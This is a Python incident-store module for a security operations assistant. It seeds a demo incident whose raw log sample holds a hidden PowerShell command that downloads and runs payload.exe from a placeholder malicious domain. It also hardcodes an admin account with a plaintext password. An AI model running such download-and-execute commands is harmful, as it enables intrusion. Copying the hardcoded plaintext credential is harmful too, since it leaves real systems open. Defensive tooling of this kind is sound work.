"""
SOC Copilot - Incident Service Layer
Provides a repository-style in-memory incident store for the FastAPI
application lifecycle and the shared-state orchestration workflow.
"""
from __future__ import annotations

from datetime import datetime, timezone
from typing import Any, Dict, List, Optional

from backend_python.logger import logger


class IncidentService:
    """In-memory repository with a production-style API boundary."""

    def __init__(self) -> None:
        self._incidents: Dict[str, Dict[str, Any]] = {}
        self._logs: Dict[str, List[Dict[str, Any]]] = {}
        self._chat: Dict[str, List[Dict[str, Any]]] = {}
        self._users: Dict[str, Dict[str, Any]] = {
            "admin": {
                "username": "admin",
                "email": "admin@soc-copilot.security",
                "password": "adminpassword",
                "role": "Lead Security Analyst",
                "joinedAt": datetime.now(timezone.utc).isoformat(),
            }
        }

    def create_empty_incident(self, inc_id: str, title: str, raw_logs: str) -> Dict[str, Any]:
        return {
            "id": inc_id,
            "title": title,
            "description": "Advanced cognitive security incident investigation.",
            "rawLogs": raw_logs,
            "status": "new",
            "currentAgent": "Supervisor",
            "logsAnalyzed": 1,
            "riskScore": 30,
            "confidenceScore": 85,
            "iocs": [],
            "mitreMappings": [],
            "hypotheses": [],
            "timeline": [],
            "endpointEvents": [],
            "approvalsRequired": [],
            "approvalsGranted": {},
            "approvalDecisions": [],
            "evidenceSummary": {
                "iocCount": 0,
                "mitreCount": 0,
                "timelineCount": 0,
                "endpointEventCount": 0,
                "riskScore": 30,
                "status": "new",
            },
            "decisionSummary": {
                "lastAction": None,
                "lastApproved": None,
                "analyst": None,
                "confidence": 0,
                "reasoning": "",
                "evidenceCount": 0,
                "timestamp": None,
            },
            "auditTrail": [
                {
                    "timestamp": datetime.now(timezone.utc).isoformat(),
                    "agent": "System",
                    "action": "INITIALIZE",
                    "details": f"Incident record {inc_id} successfully initialized.",
                }
            ],
        }

    def seed_default_incident(self) -> None:
        inc_id = "INC-2026-8841"
        raw_logs = (
            '2026-07-19T08:30:12Z Sysmon EventID=1 (ProcessCreate) Image="C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe" '
            'CommandLine="powershell.exe -ExecutionPolicy Bypass -NoProfile -WindowStyle Hidden -Command (New-Object System.Net.WebClient).DownloadFile(\'http://malicious-domain.com/payload.exe\', \'C:\\Users\\Public\\payload.exe\'); Start-Process \'C:\\Users\\Public\\payload.exe\'" '
            '2026-07-19T08:30:45Z Sysmon EventID=11 (FileCreate) TargetFilename="C:\\Users\\Public\\payload.exe" '
            '2026-07-19T08:31:05Z Security EventID=4625 TargetUserName="administrator" WorkstationName="DC-01" SubStatus="0xC000006A" ipAddress="185.220.101.5"'
        )
        incident = self.create_empty_incident(inc_id, "Ransomware Delivery & Brute Force on DC-01", raw_logs)
        incident["status"] = "investigating"
        incident["currentAgent"] = "Investigation_Agent"
        incident["riskScore"] = 95
        incident["triageDetails"] = {
            "severity": "CRITICAL",
            "deduplicated": True,
            "isFalsePositive": False,
            "businessImpact": "Active infection threat on domain infrastructure.",
            "assetCriticality": "Critical",
            "reasoning": "PowerShell download coupled with Tor IP failed logins.",
        }
        incident["iocs"] = [
            {"type": "Domain", "value": "malicious-domain.com", "source": "VirusTotal", "reputation": "malicious"},
            {"type": "URL", "value": "http://malicious-domain.com/payload.exe", "source": "VirusTotal", "reputation": "malicious"},
            {"type": "IP", "value": "185.220.101.5", "source": "AbuseIPDB", "reputation": "malicious"},
        ]
        self._incidents[inc_id] = incident
        self._chat[inc_id] = [{"role": "assistant", "content": "Welcome! Loaded logs from INC-2026-8841."}]
        logger.info("INCIDENT_SERVICE", f"Seed incident loaded: {inc_id}")

    def register_user(self, username: str, payload: Dict[str, Any]) -> Dict[str, Any]:
        self._users[username] = payload
        return payload

    def get_user(self, username: str) -> Optional[Dict[str, Any]]:
        return self._users.get(username)

    def list_incidents(self) -> List[Dict[str, Any]]:
        return list(self._incidents.values())

    def get_incident(self, inc_id: str) -> Optional[Dict[str, Any]]:
        return self._incidents.get(inc_id)

    def set_logs(self, inc_id: str, logs: List[Dict[str, Any]]) -> None:
        self._logs[inc_id] = logs

    def get_logs(self, inc_id: str) -> List[Dict[str, Any]]:
        return self._logs.get(inc_id, [])

    def set_chat_history(self, inc_id: str, history: List[Dict[str, Any]]) -> None:
        self._chat[inc_id] = history

    def get_chat_history(self, inc_id: str) -> List[Dict[str, Any]]:
        return self._chat.get(inc_id, [])

    def store_incident(self, incident: Dict[str, Any]) -> None:
        self._incidents[incident["id"]] = incident


incident_service = IncidentService()
incident_service.seed_default_incident()
